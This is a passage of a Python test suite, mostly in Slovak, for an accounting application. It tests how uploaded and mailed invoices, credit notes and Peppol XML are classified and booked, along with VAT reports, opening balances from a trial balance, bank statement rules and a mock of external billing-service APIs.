        assert C.get(V + f"/documents/{d['id']}/peppol.xml").status_code == 400 and C.get(V + f"/documents/{d['id']}/invoice.pdf").status_code == 404
        kv = C.get(V + "/vat/2026-12").json()["kv"]["sections"]["A1"]
        assert [(x["f"], x["z"]) for x in kv] == [("2026007", 1000.0), ("2026007", 200.0)] or sorted((x["f"], x["z"]) for x in kv) == [("2026007", 200.0), ("2026007", 1000.0)]
        # hlavička vystavenej faktúry mimo programu sa dá opraviť (faktúra z programu nie); číslo ostáva v rade FVX
        assert C.post(V + f"/documents/{d['id']}/unpost").status_code == 200
        h = C.patch(V + f"/documents/{d['id']}", json={"date_due": "2026-12-31", "text": "Projekt a knihy"}).json()
        assert h["date_due"] == "2026-12-31" and h["number"] == "FVX2026-0001" and "date_due" in h["changed"]
        # ten istý súbor druhý raz: odmietne sa už pri nahratí
        again = up("faktura_2026007.pdf", own)
        assert "druhýkrát sa nenahráva" in again.get("detail", "") and "FVX2026-0001" in again["detail"]
        # to isté číslo faktúry v inom súbore: ostane v schránke s dôvodom, nič sa nenavrhne
        same_no = up("faktura_2026007_kopia.pdf", smp.invoice("Faktúra", "2026007", me, odb, "2026-12-10", "2026-12-24", two, "2026007", "Kópia faktúry."))
        r = read(same_no)["documents"][0]
        s = doc(r["id"])
        assert r["decision"] == "ask" and s["status"] == "inbox" and s["kind"] == "FP" and not s["entries"] and "už je v dokladoch ako FVX2026-0001" in s["ai_note"] and s["meta"]["read"]["issued"] is True
        C.delete(V + f"/documents/{s['id']}")
        # prijatá faktúra ide ďalej ako doteraz: návrh nákladu
        got = read(up("faktura_dodavatel.pdf", smp.invoice("Faktúra", "20260471", dod, me, "2026-12-08", "2026-12-22", [("Kancelársky papier", 80.0, 23)], "20260471")))["documents"][0]
        gd = doc(got["id"])
        assert got["decision"] == "book" and gd["kind"] == "FP" and gd["ext_number"] == "20260471" and "99777003" in gd["ai_note"] and {e["d"] for e in gd["entries"]} == {"321"} and "party" not in gd["meta"]["read"]
        # dobropis k vystavenej faktúre: záporné sumy, odkaz na pôvodnú faktúru (KV C.1), ten istý VS v saldokonte
        cr = read(up("dobropis_2026008.pdf", smp.invoice("Dobropis", "2026008", me, odb, "2026-12-15", "2026-12-29", [("Oprava ceny projektu", -100.0, 23)], "2026008", "Opravná faktúra k faktúre 2026007.")))["documents"][0]
        cd = doc(cr["id"])
        assert cr["decision"] == "issue" and cd["kind"] == "FV" and cd["number"] == "FVX2026-0002" and cd["total"] == -123.0 and cd["meta"]["corrects"] == {"number": "2026007"}
        assert sorted((e["md"], e["d"], e["amount"]) for e in cd["entries"]) == [("343", "311", 23.0), ("602", "311", 100.0)] and {e["ref"] for e in cd["entries"]} == {"2026007"} and not costs(cd)
        # odberateľ bez IČO (občan): partner podľa mena, v kontrolnom výkaze by šiel do D.2
        cit = read(up("faktura_2026009.pdf", smp.invoice("Faktúra", "2026009", me, {"name": "Ing. Peter Demo", "addr": "Bytová 7, 841 01 Bratislava"}, "2026-12-16", "2026-12-30", [("Návrh kuchyne", 300.0, 23)], "2026009")))["documents"][0]
        ci = doc(cit["id"])
        assert cit["decision"] == "issue" and ci["kind"] == "FV" and ci["partner"] == "Ing. Peter Demo" and ci["total"] == 369.0 and {(e["md"], e["d"]) for e in ci["entries"]} == {("311", "602"), ("311", "343")}
        assert db.one("SELECT ico, ic_dph FROM partners WHERE id=?", (ci["partner_id"],)) == {"ico": None, "ic_dph": None}
        # faktúra bez dane do iného členského štátu: kód dodania do IČŠ podľa IČ DPH odberateľa; doma bez dôvodu ostáva riadok bez kódu DPH s upozornením
        at = {"name": "Kunde Muster GmbH", "addr": "Ring 1, 1010 Wien", "ico": "", "dic": "", "ic_dph": "ATU99000020"}
        eu = doc(read(up("faktura_2026010.pdf", smp.invoice("Faktúra", "2026010", me, at, "2026-12-17", "2026-12-31", [("Design services", 500.0, 0)], "2026010")))["documents"][0]["id"])
        assert eu["kind"] == "FV" and [(e["md"], e["d"], e["amount"], e["vat_code"]) for e in eu["entries"]] == [("311", "602", 500.0, "VEUS")] and "IČŠ" in eu["ai_note"]
        z0 = doc(read(up("faktura_2026011.pdf", smp.invoice("Faktúra", "2026011", me, odb, "2026-12-17", "2026-12-31", [("Školenie", 150.0, 0)], "2026011")))["documents"][0]["id"])
        assert z0["kind"] == "FV" and [(e["amount"], e["vat_code"]) for e in z0["entries"]] == [(150.0, None)] and "bez kódu DPH" in z0["ai_note"] and z0["ai_conf"] < 0.8
        rc = doc(read(up("faktura_2026012.pdf", smp.invoice("Faktúra", "2026012", me, odb, "2026-12-17", "2026-12-31", [("Stavebné práce", 900.0, 0)], "2026012", "Prenesenie daňovej povinnosti podľa § 69 ods. 12.")))["documents"][0]["id"])
        assert [(e["amount"], e["vat_code"]) for e in rc["entries"]] == [(900.0, "VPDP")]
        # ---- 1. neisté: bez označení a bez známeho účtu sa program pýta; náklad nevznikne, kým účtovník nerozhodne
        plain = lambda number, a, b, iban: smp.text_pdf(f"Faktúra č. {number}", [f"{a['name']}, IČO: {a['ico']}, DIČ: {a['dic']}, IČ DPH: {a['ic_dph']}", f"{b['name']}, IČO: {b['ico']}, DIČ: {b['dic']}, IČ DPH: {b['ic_dph']}",
                                                                                 "Dátum vystavenia: 18.12.2026   Dátum splatnosti: 31.12.2026", f"Variabilný symbol: {number}   IBAN: {iban}",
                                                                                 "Konzultácie 400,00 23 92,00 492,00", "K úhrade: 492,00 EUR"])
        q = read(up("faktura_2026013.pdf", plain("2026013", me, odb, "SK3112000000198742637541")))["documents"][0]
        qd = doc(q["id"])
        assert q["decision"] == "ask" and qd["status"] == "inbox" and qd["kind"] == "FP" and not qd["entries"] and qd["partner"] is None and "Náklad sa z nej preto nenavrhol" in qd["ai_note"]
        rd = qd["meta"]["read"]
        assert rd["party"]["role"] == "unknown" and rd["party"]["other"]["ico"] == "99777002" and rd["lines"] == [{"base": 400.0, "rate": 23}] and rd["number"] == "2026013" and "issued" not in rd
        # 3. tlačidlo Zaevidovať ako vystavenú: formulár pošle prečítané údaje, príloha prejde, doklad zo schránky zanikne
        body = {"kind": "FV", "from_doc": qd["id"], "partner": {"name": "Ateliér Kocka, s. r. o.", **rd["party"]["other"]}, "ext_number": rd["number"], "vs": rd["vs"], "date_issue": qd["date_issue"],
                "date_due": rd["date_due"], "lines": [{"account": "602", "base": l["base"], "vat_code": f"V{l['rate']:g}"} for l in rd["lines"]]}
        assert C.post(V + "/documents", json={**body, "from_doc": d["id"]}).status_code == 400 and C.post(V + "/documents", json={**body, "ext_number": ""}).status_code == 400
        assert "už je v dokladoch ako FVX2026-0001" in C.post(V + "/documents", json={**body, "ext_number": "2026007"}).json()["needs_confirm"]         # to isté číslo druhý raz: otázka
        fv = C.post(V + "/documents", json=body).json()
        assert fv["kind"] == "FV" and fv["number"].startswith("FVX2026-") and fv["ext_number"] == "2026013" and fv["status"] == "proposed" and fv["meta"]["external"] is True and fv["file_name"] == "faktura_2026013.pdf"
        assert fv["partner_id"] == d["partner_id"] and sorted((e["md"], e["d"], e["amount"]) for e in fv["entries"]) == [("311", "343", 92.0), ("311", "602", 400.0)]
        assert C.get(V + f"/documents/{qd['id']}").status_code == 404 and C.get(V + f"/documents/{fv['id']}/file").status_code == 200
        assert "druhýkrát sa nenahráva" in up("faktura_2026013.pdf", plain("2026013", me, odb, "SK3112000000198742637541")).get("detail", "")              # odtlačok súboru prešiel s prílohou
        # vlastný účet firmy ako účet na úhradu rozhodne aj bez označení: vystavená
        q2 = read(up("faktura_2026014.pdf", plain("2026014", me, odb, me["iban"])))["documents"][0]
        assert q2["decision"] == "issue" and doc(q2["id"])["kind"] == "FV" and "účet na úhradu je účet firmy" not in (doc(q2["id"])["ai_note"] or "")
        # neistá faktúra, o ktorej účtovník povie, že je prijatá: až potom vznikne návrh nákladu
        q3 = up("faktura_2026990.pdf", plain("2026990", dod, me, "SK3112000000198742637541"))
        r3 = read(q3)["documents"][0]
        assert r3["decision"] == "ask" and not doc(q3["id"])["entries"] and C.post(V + f"/documents/{q3['id']}/read?wait=1&side=bad").status_code == 400
        r3 = read(q3, "&side=received")["documents"][0]
        d3 = doc(r3["id"])
        assert r3["decision"] == "book" and d3["kind"] == "FP" and {e["d"] for e in d3["entries"]} == {"321"} and d3["ext_number"] == "2026990" and "99777003" in d3["ai_note"]
        # účet dodávateľa z adresára rozhodne nabudúce sám: prijatá
        pid = C.post(V + "/partners", json={"name": dod["name"], "ico": dod["ico"], "ic_dph": dod["ic_dph"], "iban": "SK3112000000198742637541"}).json()["id"]
        r4 = read(up("faktura_2026991.pdf", plain("2026991", dod, me, "SK3112000000198742637541")))["documents"][0]
        assert r4["decision"] == "book" and doc(r4["id"])["kind"] == "FP" and doc(r4["id"])["partner_id"] == pid
        # ručný zápis vystavenej faktúry riadkami (bez dokladu zo schránky) ostáva ako doteraz: rad faktúr programu a dá sa poslať cez poštára
        m1 = C.post(V + "/documents", json={"kind": "FV", "partner": "Ateliér Kocka, s. r. o.", "ext_number": "R-20", "date_issue": "2026-12-20", "lines": [{"account": "602", "base": 50, "vat_code": "V23"}]}).json()
        assert m1["number"] == "FV2026-0001" and not (m1["meta"] or {}).get("external")
        # ---- tá istá cesta poštou: klient pošle kópiu svojej faktúry na adresu firmy, v schránke z nej nie je náklad
        from tests.fake_imap import FakeImap, message
        srv = FakeImap().start()
        try:
            for k_, v_ in srv.env().items():
                monkeypatch.setenv(k_, v_)
            assert C.post(V + "/mailbox/senders", json={"address": "fakturacia@vlastne.test"}).status_code == 200
            srv.add(message("fakturacia@vlastne.test", "99777001@prijem.test", "Faktúra 2026015", [("faktura_2026015.pdf", smp.invoice("Faktúra", "2026015", me, odb, "2026-12-19", "2027-01-02", [("Dozor", 250.0, 23)], "2026015"), "application/pdf")]))
            got_ = C.post("/api/v1/mailbox/fetch").json()
            assert got_["taken"] == 1 and got_["docs"] == 1, got_
        finally:
            srv.stop()
        mailed = next(x for x in C.get(V + "/documents?status=inbox").json() if x["file_name"] == "faktura_2026015.pdf")
        assert mailed["kind"] == "FP" and mailed["source"] == "mail" and mailed["waiting"] is True
        md = doc(read(mailed)["documents"][0]["id"])
        assert md["kind"] == "FV" and md["number"].startswith("FVX2026-") and md["source"] == "mail" and md["ext_number"] == "2026015" and {(e["md"], e["d"]) for e in md["entries"]} == {("311", "602"), ("311", "343")} and not costs(md)
        # ---- s modelom: to isté, a keď model prečíta vlastnú faktúru ako prijatú, text dokladu to zastaví
        rec = tmp_path / "zaznamy"
        rec.mkdir()
        ans = lambda data, docs: (rec / f"read_{hashlib.sha256(data).hexdigest()[:20]}.json").write_text(json.dumps({"documents": docs}, ensure_ascii=False), encoding="utf8")
        party = lambda who: {"name": who["name"], "ico": who.get("ico") or None, "ic_dph": who.get("ic_dph") or None, "person": False}
        assert C.put("/api/v1/ai", json={"engine": "replay", "replay": str(rec)}).json()["ready"] and C.patch(V, json={"ai_read": 1}).status_code == 200
        f1 = smp.invoice("Faktúra", "2026030", me, odb, "2026-12-21", "2027-01-04", two, "2026030")
        ans(f1, [smp._inv_answer("invoice", "2026030", me, party(odb), "2026-12-21", "2027-01-04", two, "2026030", "Faktúra za projekt interiéru a knihy")])
        a1 = read(up("faktura_2026030.pdf", f1))["documents"][0]
        ad = doc(a1["id"])
        assert a1["decision"] == "issue" and ad["kind"] == "FV" and ad["number"].startswith("FVX2026-") and ad["ext_number"] == "2026030" and ad["partner_id"] == d["partner_id"] and not ad["ai_note"].startswith("[program")
        assert sorted((e["md"], e["d"], e["amount"], e["vat_code"]) for e in ad["entries"]) == [("311", "343", 10.0, "V5"), ("311", "343", 230.0, "V23"), ("311", "602", 200.0, "V5"), ("311", "602", 1000.0, "V23")]
        assert {e["text"] for e in ad["entries"] if e["d"] == "602"} == {"Projekt interiéru", "Odborné knihy"} and not costs(ad)
        f2 = smp.invoice("Faktúra", "2026031", me, odb, "2026-12-21", "2027-01-04", [("Dozor stavby", 700.0, 23)], "2026031")
        ans(f2, [smp._inv_answer("invoice", "2026031", odb, party(me), "2026-12-21", "2027-01-04", [("Dozor stavby", 700.0, 23)], "2026031", "Faktúra za dozor stavby")])       # model si strany pomýlil
        a2 = read(up("faktura_2026031.pdf", f2))["documents"][0]
        bd = doc(a2["id"])
        assert a2["decision"] == "ask" and bd["kind"] == "FP" and not bd["entries"] and "model a označenia" in bd["ai_note"] and bd["meta"]["read"]["party"]["role"] == "unknown"
        f3 = smp.invoice("Dobropis", "2026032", me, odb, "2026-12-22", "2027-01-05", [("Oprava ceny projektu", -50.0, 23)], "2026032", "Opravná faktúra k faktúre 2026030.")
        ans(f3, [smp._inv_answer("credit_note", "2026032", me, party(odb), "2026-12-22", "2027-01-05", [("Oprava ceny projektu", 50.0, 23)], "2026032", "Dobropis k faktúre 2026030", ref_number="2026030")])
        a3 = doc(read(up("dobropis_2026032.pdf", f3))["documents"][0]["id"])
        assert a3["kind"] == "FV" and a3["total"] == -61.5 and a3["meta"]["corrects"] == {"number": "2026030"} and {e["ref"] for e in a3["entries"]} == {"2026030"} and not costs(a3)
        # Peppol XML, v ktorom je firma dodávateľ (faktúra z iného systému): tiež faktúra mimo programu - rad FVX, cez poštára sa neponúka
        own_fv = C.post(V + "/invoices", json={"kind": "FV", "partner_id": d["partner_id"], "date_issue": "2026-12-23", "date_tax": "2026-12-23", "post": True,
                                               "lines": [{"text": "Služba", "qty": 1, "price": 100, "vat_code": "V23"}]}).json()
        assert own_fv["number"] == "FV2026-0002" and "draft" not in own_fv["ipostar"]                  # faktúra z programu: rad programu, poslať sa dá
        xml = C.get(V + f"/documents/{own_fv['id']}/peppol.xml").content.replace(f">{own_fv['ext_number']}<".encode(), b">INY-2026-55<")
        ub = C.post(V + "/inbox?filename=iny_system.xml", content=xml).json()
        assert ub["kind"] == "FV" and ub["number"].startswith("FVX2026-") and ub["ext_number"] == "INY-2026-55" and ub["meta"]["external"] is True and ub["ipostar"]["draft"] is True
        assert ledger.next_number(cid, "FV", "2026-12-23") == "FV2026-0003"
        # tá istá cesta s preddavkom: upozornenie na kontrolu nesmie zmazať značku, že faktúra vznikla mimo programu
        pre = xml.replace(b">INY-2026-55<", b">INY-2026-56<").replace(b"<cbc:PayableAmount", b'<cbc:PrepaidAmount currencyID="EUR">23.00</cbc:PrepaidAmount><cbc:PayableAmount')
        up_ = C.post(V + "/inbox?filename=iny_preddavok.xml", content=pre).json()
        assert up_["meta"]["flags"] and "preddavok" in up_["ai_note"] and up_["number"].startswith("FVX2026-")
        assert C.post(V + f"/documents/{up_['id']}/post").status_code == 200
        up_ = C.get(V + f"/documents/{up_['id']}").json()
        assert up_["status"] == "posted" and up_["meta"].get("external") is True and up_["ipostar"]["draft"] is True
        # klient vidí faktúru mimo programu len na čítanie: bez riadkov faktúry z formulára, so značkou external
        k = db.one("SELECT * FROM documents WHERE id=?", (ad["id"],))
        from app.main import _client_doc, Actor
        assert _client_doc({**k}, Actor("klient", "client"))["meta"] == {"external": True}
    finally:
        C.put("/api/v1/ai", json={"engine": "off"})
        C.patch(V, json={"ai_read": 0})


def test_findings_from_writing_the_manual_section_a_and_the_clear_ones_of_b(tmp_path):
    """A.1: Nový partner s IČO, ktoré už v adresári je, existujúceho partnera neprepíše. A.2: dobropis prečítaný
    zo súboru ide do kontrolného výkazu ako opravná faktúra (C.2), aj ten prečítaný staršou verziou, a číslo pôvodnej faktúry sa dá opraviť v hlavičke.
    B.5 dni po splatnosti zálohovej faktúry k zvolenému dňu, B.6 suma v otázke o duplicite, B.7 hláška pri faktúre bez partnera, B.11 uzavretie
    obdobia DPH, ktoré sa ešte neskončilo, B.12 doklad po zmazaní posledného riadka neostane prázdny medzi zaúčtovanými."""
    import datetime
    import importlib.util
    from app import db
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(smp)
    me = {"name": "Nálezy z návodu s. r. o.", "addr": "Návodná 1, 811 01 Bratislava", "ico": "99778001", "dic": "2099778001", "ic_dph": "SK2099778001"}
    cid = C.post("/api/v1/companies", json={**{k: me[k] for k in ("name", "ico", "dic", "ic_dph")}, "vat_payer": 1, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    doc = lambda i: C.get(V + f"/documents/{i}").json()
    # ---- A.1
    p1 = C.post(V + "/partners", json={"name": "Starý partner, s. r. o.", "ico": "99778002", "dic": "2099778002", "ic_dph": "SK2099778002", "iban": "SK3112000000198742637541", "street": "Dlhá 5"}).json()
    again = C.post(V + "/partners", json={"name": "Starý partner", "ico": "99778002", "only_new": True}).json()
    assert again["exists"] is True and again["id"] == p1["id"] and again["dic"] == "2099778002"
    assert C.post(V + "/partners", json={"name": "starý partner, s. r. o.", "only_new": True}).json().get("exists") is True               # ten istý názov bez čísel
    kept = db.one("SELECT * FROM partners WHERE id=?", (p1["id"],))
    assert (kept["dic"], kept["ic_dph"], kept["iban"], kept["street"], kept["name"]) == ("2099778002", "SK2099778002", "SK3112000000198742637541", "Dlhá 5", "Starý partner, s. r. o.")
    fresh = C.post(V + "/partners", json={"name": "Nový partner, s. r. o.", "ico": "99778003", "only_new": True}).json()
    assert "exists" not in fresh and fresh["id"] != p1["id"] and C.post(V + "/partners", json={"name": "Starý partner, s. r. o.", "ico": "99778002"}).json()["id"] == p1["id"]      # bez only_new ako doteraz
    # ---- A.2: prijatá faktúra a dobropis k nej, oba prečítané zo súboru bez modelu
    sup = {"name": "Starý partner, s. r. o.", "addr": "Dlhá 5, 811 06 Bratislava", "ico": "99778002", "dic": "2099778002", "ic_dph": "SK2099778002", "iban": "SK3112000000198742637541"}
    up = lambda n, data: C.post(V + f"/inbox?filename={n}&kind=FP", content=data).json()
    read = lambda d: C.post(V + f"/documents/{d['id']}/read?wait=1").json()["documents"][0]
    inv = read(up("fa_7001.pdf", smp.invoice("Faktúra", "20267001", sup, me, "2026-11-10", "2026-11-24", [("Toner", 200.0, 23)], "20267001")))
    assert inv["decision"] == "book" and C.post(V + f"/documents/{inv['id']}/post", json={"force": True}).json()["status"] == "posted"
    cr = read(up("dobropis_7002.pdf", smp.invoice("Dobropis", "D20267002", sup, me, "2026-11-20", "2026-12-04", [("Vrátený toner", -50.0, 23)], "20267002", "Opravná faktúra k faktúre č. 20267001.")))
    cd = doc(cr["id"])
    assert cr["decision"] == "book" and cd["meta"]["corrects"] == {"number": "20267001"} and cd["meta"]["read"]["credit_of"]["id"] == inv["id"] and cd["total"] == -61.5
    assert {e["ref"] for e in cd["entries"]} == {"20267001"} and C.post(V + f"/documents/{cd['id']}/post", json={"force": True}).json()["status"] == "posted"
    kv = lambda: C.get(V + "/vat/2026-11").json()["kv"]["sections"]
    assert [(x["f"], x["fp"]) for x in kv()["C2"]] == [(cd["ext_number"], "20267001")] and all(x["z"] > 0 for x in kv()["B2"])
    # doklad prečítaný staršou verziou má odkaz len v read.credit_of: do C.2 ide aj tak, bez opravy údajov
    old = json.loads(db.one("SELECT meta FROM documents WHERE id=?", (cd["id"],))["meta"])
    old.pop("corrects")
    db.run("UPDATE documents SET meta=? WHERE id=?", (json.dumps(old, ensure_ascii=False), cd["id"]))
    db.commit()
    assert [(x["f"], x["fp"]) for x in kv()["C2"]] == [(cd["ext_number"], "20267001")]
    # hlavička: nezmenené číslo nie je zmena, nové číslo sa zapíše a riadky sa prepárujú, prázdne odkaz zruší
    h = C.patch(V + f"/documents/{cd['id']}", json={"corrects": "20267001", "text": "Vrátený toner 11/2026"}).json()
    assert h["changed"] == ["text"]
    h = C.patch(V + f"/documents/{cd['id']}", json={"corrects": "20267009", "force": True}).json()
    assert h["changed"] == ["corrects"] and h["meta"]["corrects"] == {"number": "20267009"} and {e["ref"] for e in h["entries"]} == {"20267009"} and [x["fp"] for x in kv()["C2"]] == ["20267009"]
    h = C.patch(V + f"/documents/{cd['id']}", json={"corrects": "", "force": True}).json()
    assert "corrects" not in h["meta"] and "credit_of" not in h["meta"]["read"] and not kv()["C2"] and any(x["z"] < 0 for x in kv()["B2"])
    assert C.patch(V + f"/documents/{cd['id']}", json={"corrects": "20267001", "force": True}).json()["meta"]["corrects"] == {"number": "20267001"}
    # ---- B.6 a B.7: faktúra zapísaná riadkami nemá sumu v hlavičke - otázka o duplicite ju berie z riadkov na 321, v slovenskom zápise
    body = {"kind": "FP", "partner_id": p1["id"], "ext_number": "R-77", "date_issue": "2026-12-01", "post": True, "lines": [{"account": "518", "base": 1000, "vat_code": "N23"}]}
    first = C.post(V + "/documents", json=body).json()
    assert first["status"] == "posted" and "(1 230,00 EUR)" in C.post(V + "/documents", json=body).json()["needs_confirm"]
    r = C.post(V + "/documents", json={**body, "partner_id": None, "ext_number": "R-78"})
    assert r.status_code == 400 and "vyplň pole Partner" in r.json()["detail"] and "Doklad FP" not in r.json()["detail"] and "Upraviť hlavičku" not in r.json()["detail"]
    # ---- B.12: posledný riadok zaúčtovaného dokladu sa nezmaže, predposledný áno
    pd = C.post(V + "/documents", json={"kind": "ID", "date_issue": "2026-12-02", "post": True, "entries": [{"md": "501", "d": "211", "amount": 10, "text": "a"}, {"md": "501", "d": "211", "amount": 5, "text": "b"}]}).json()
    e1, e2 = pd["entries"]
    assert C.delete(V + f"/entries/{e1['id']}").status_code == 200
    assert doc(pd["id"])["status"] == "posted" and C.delete(V + f"/entries/{e2['id']}").status_code == 200
    gone = doc(pd["id"])
    assert gone["status"] == "inbox" and not gone["entries"] and gone["posted_by"] is None and C.delete(V + f"/documents/{pd['id']}").status_code == 200
    # ---- B.5: prijatá zálohová faktúra v saldokonte k dňu - dni po splatnosti od zvoleného dňa, nie od dneška
    zp = C.post(V + "/documents", json={"kind": "ZP", "partner_id": p1["id"], "ext_number": "ZF-1", "vs": "9001", "date_issue": "2026-12-01", "date_due": "2026-12-16", "lines": [{"account": "314", "base": 100, "vat_code": ""}]}).json()
    days = lambda day: next(x for x in C.get(V + f"/reports/open-items?date_to={day}").json() if x.get("advance") and x["doc_number"] == zp["number"])["overdue_days"]
    assert days("2026-12-14") == 0 and days("2026-12-20") == 4
    # ---- B.11: uzavretie obdobia DPH, ktoré ešte beží, sa z obrazovky pýta (požiadavka so seen); bez seen ako doteraz
    today = datetime.date.today()
    per = f"{today.year}-{today.month:02d}"
    seen = C.get(V + f"/vat/{per}").json().get("seen") or {}
    ask = C.post(V + f"/vat/{per}/close", json={"seen": seen}).json()
    assert "Obdobie sa ešte neskončilo" in ask["needs_confirm"] and not C.get(V + f"/vat/{per}").json()["lock"].get("closed")


def test_opening_balances_from_trial_balance_and_prior_column():
    """Predvaha minulého roka z iného programu: počiatočné stavy, výsledok na 431 a stĺpec minulého obdobia vo výkazoch (app/opening.py)."""
    cid = C.post("/api/v1/companies", json={"name": "Prechod z iného programu s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]
    V = f"/api/v1/c/{cid}"
    head = "Účet;Názov;Konečný stav MD;Konečný stav DAL;Partner;IČO;VS;Splatnosť\n"
    good = head + ("221;Banka;4 000,00;0\n311;Odberatelia;1 500,50;0;Alfa vzor s. r. o.;99002001;2025014;15.01.2026\n411;Základné imanie;0;5 000,00\n"
                   "518;Služby;2 499,50;0\n602;Tržby;0;3 000,00\nSpolu;;8 000,00;8 000,00\n")
    send = lambda text, dry=1: C.post(V + f"/opening?dry={dry}", content=text.encode("utf-8") if isinstance(text, str) else text)
    # neúplná predvaha sa nezapíše
    r = send(good.replace("602;Tržby;0;3 000,00\n", "")).json(); assert r["error_count"] == 1 and "3000.00" in r["errors"][0], r
    assert send(good.replace("602;Tržby;0;3 000,00\n", ""), 0).status_code == 400
    assert send(head + "998;Neznámy;10,00;10,00\n999;x;5,00;5,00").json()["error_count"] >= 1
    r = send(good).json(); assert (r["error_count"], r["result"], r["accounts"], r["difference"]) == (0, 500.5, 3, 0) and not r["warnings"], r
    assert C.get(V + "/documents?all=1").json() == []                                        # kontrola nič nezapísala
    # súčtový riadok syntetického účtu s analytikami sa nezdvojí; jeden stĺpec so znamienkom a tabulátory
    r = send("účet\tzostatok\n221\t4000\n221.100\t3000\n221.200\t1000\n411\t-4000\n").json(); assert (r["error_count"], r["assets"], r["accounts"]) == (0, 4000, 3) and len(r["warnings"]) == 1, r
    assert send(good, 0).status_code == 200
    tb = {x["account"]: x["ks"] for x in C.get(V + "/reports/trial-balance").json()["rows"]}
    assert (tb["221"], tb["311"], tb["411"], tb["431"]) == (4000, 1500.5, -5000, -500.5) and "518" not in tb
    item = [o for o in C.get(V + "/reports/open-items").json() if o["account"].startswith("311")] if C.get(V + "/reports/open-items").status_code == 200 else None
    if item is not None:
        assert (item[0]["ref"], item[0]["balance"], item[0]["date_due"]) == ("2025014", 1500.5, "2026-01-15")
    # stĺpec minulého obdobia: súvaha aj výkaz ziskov a strát z predvahy
    uz = C.get(V + "/reports/statements?form=MUJ").json()
    assert uz["prev"]["suvaha"]["r01"] == 5500 or abs(uz["prev"]["suvaha"]["r01"] - 5500.5) <= 1
    assert abs(uz["prev"]["vzas"]["r38"] - 500.5) <= 1 and uz["vzas"].get("r38", 0) == 0
    x = _xsd_ok(C.get(V.replace("/api", "/api") + "/export/uz.xml?form=MUJ").content, "uzmuj-2014.xsd") if C.patch(V, json={"dic": "2099123400", "ico": "99001234", "nace": "62100", "city": "Nitra", "zip": "94901"}).status_code == 200 else None
    assert x.findtext("hlavicka/bPredObdobie/od/rok") == "2025"
    pod = C.get(V + "/reports/statements?form=POD").json(); assert pod["prev"] and pod["prev"]["pasiva"]
    assert send(good, 0).status_code == 400                                                    # druhýkrát sa nenačíta
    assert C.delete(V + "/opening/prior").json()["deleted"] == 5 and C.get(V + "/reports/statements?form=MUJ").json()["prev"] is None


def test_bank_rules_for_non_payer():
    """Neplatiteľ DPH: platba daňovému úradu sa nenavrhne na 343; daň z príjmov podľa textu ide na 341."""
    ent = lambda d, a, nm, t: f'<Ntry><Amt Ccy="EUR">{a}</Amt><CdtDbtInd>DBIT</CdtDbtInd><BookgDt><Dt>{d}</Dt></BookgDt><NtryDtls><TxDtls><RltdPties><Cdtr><Nm>{nm}</Nm></Cdtr></RltdPties><RmtInf><Ustrd>{t}</Ustrd></RmtInf></TxDtls></NtryDtls></Ntry>'
    body = ent("2026-03-30", 100, "Daňový úrad", "dan z prijmov 2025") + ent("2026-04-30", 50, "Daňový úrad", "platba") + ent("2026-05-30", 7.5, "Vzorová banka", "poplatky")
    camt = lambda n: ('<?xml version="1.0"?><Document xmlns="urn:iso:std:iso:20022:tech:xsd:camt.053.001.02"><BkToCstmrStmt><Stmt><Id>' + n + '</Id><Acct><Id><IBAN>SK2111000000002900009999</IBAN></Id></Acct>' + body + "</Stmt></BkToCstmrStmt></Document>").encode()
    for payer, want in ((0, ["341", "378.999", "568"]), (1, ["341", "343", "568"])):
        cid = C.post("/api/v1/companies", json={"name": f"Pravidlá banky {payer} s. r. o.", "vat_payer": payer, "year": 2026, "iban": "SK2111000000002900009999"}).json()["id"]; V = f"/api/v1/c/{cid}"
        assert C.post(V + "/inbox?filename=vypis.xml", content=camt(f"R{payer}")).status_code == 200
        d = C.get(V + "/documents?all=1").json()[0]
        assert [e["md"] for e in C.get(V + f"/documents/{d['id']}").json()["entries"]] == want


# ------------------------------------------------------------------ fakturačné programy klientov (billing.py)
class _Fakt:
    """Napodobená SuperFaktúra, KROS Fakturácia a Doklado podľa ich verejnej dokumentácie (stav 26. 12. 2026)."""
    def __init__(self, ico="51000001", dic="2021000001"):
        self.calls, self.ico, self.dic, self.sf, self.exp, self.kros, self.dk, self.bad = [], ico, dic, [], [], [], [], None

    @staticmethod
    def sf_inv(i, no, items, typ="regular", client=None, summary=None, **inv):
        """items: (názov, množstvo, cena bez DPH, sadzba); suma riadka je item_price ako v dokumentácii."""
        rows = [{"id": f"{i}{n}", "name": t, "description": "", "quantity": f"{q:.5f}", "unit_price": p, "item_price": round(q * p, 2), "tax": r} for n, (t, q, p, r) in enumerate(items)]
        net, vat = sum(x["item_price"] for x in rows), round(sum(x["item_price"] * x["tax"] / 100 for x in rows), 2)
        cl = {"name": "Odberateľ SF, s. r. o.", "ico": "99000555", "dic": "2099000555", "ic_dph": "SK2099000555", "address": "Dlhá 1", "city": "Nitra", "zip": "949 01", "Country": {"iso": "sk", "eu": True}, **(client or {})}
        return {"Invoice": {"id": str(i), "invoice_no_formatted": no, "type": typ, "amount": f"{net:.2f}", "vat": f"{vat:.2f}", "created": "2026-12-05 10:00:00", "delivery": "2026-12-04 00:00:00", "due": "2026-12-19",
                            "invoice_currency": "EUR", "variable": no, "token": "c3b05c50", "modified": "2026-12-05 10:00:00", "vat_transfer": None, "special_vat_scheme": None, "deposit": "0.00", "name": f"Faktúra {no}", **inv},
                "ClientData": cl, "InvoiceItem": rows, **({"Summary": summary} if summary else {})}

    def __call__(self, l, method, path, params=None, body=None):
        self.calls.append((l["provider"], method, path, params, body))
        J = lambda st, o: (st, {}, json.dumps(o).encode())
        if self.bad:
            return self.bad
        if l["api_key"].startswith("zly"):
            return J(401, {"error": 1})
        if l["provider"] == "superfaktura":
            if path.startswith("/users/"):
                return J(200, {"data": {"1": {"UserProfile": {"id": "77", "company_name": "Klient SF", "ico": self.ico, "dic": self.dic}}}})
            if path.startswith("/slo/invoices/pdf/"):
                return 200, {}, b"%PDF-1.4 faktura"
            size, page = int(re.search(r"per_page:(\d+)", path)[1]), int(re.search(r"/page:(\d+)", path)[1])
            src = self.sf if path.startswith("/invoices/") else self.exp
            return J(200, {"itemCount": len(src), "items": src[(page - 1) * size:page * size]})
        if l["provider"] == "kros":
            return J(200, {}) if path == "/api/auth/check" else J(200, {"data": self.kros[params.get("Skip", 0):][:params["Top"]]})
        d = body["data"]
        if path == "/v2/documents":
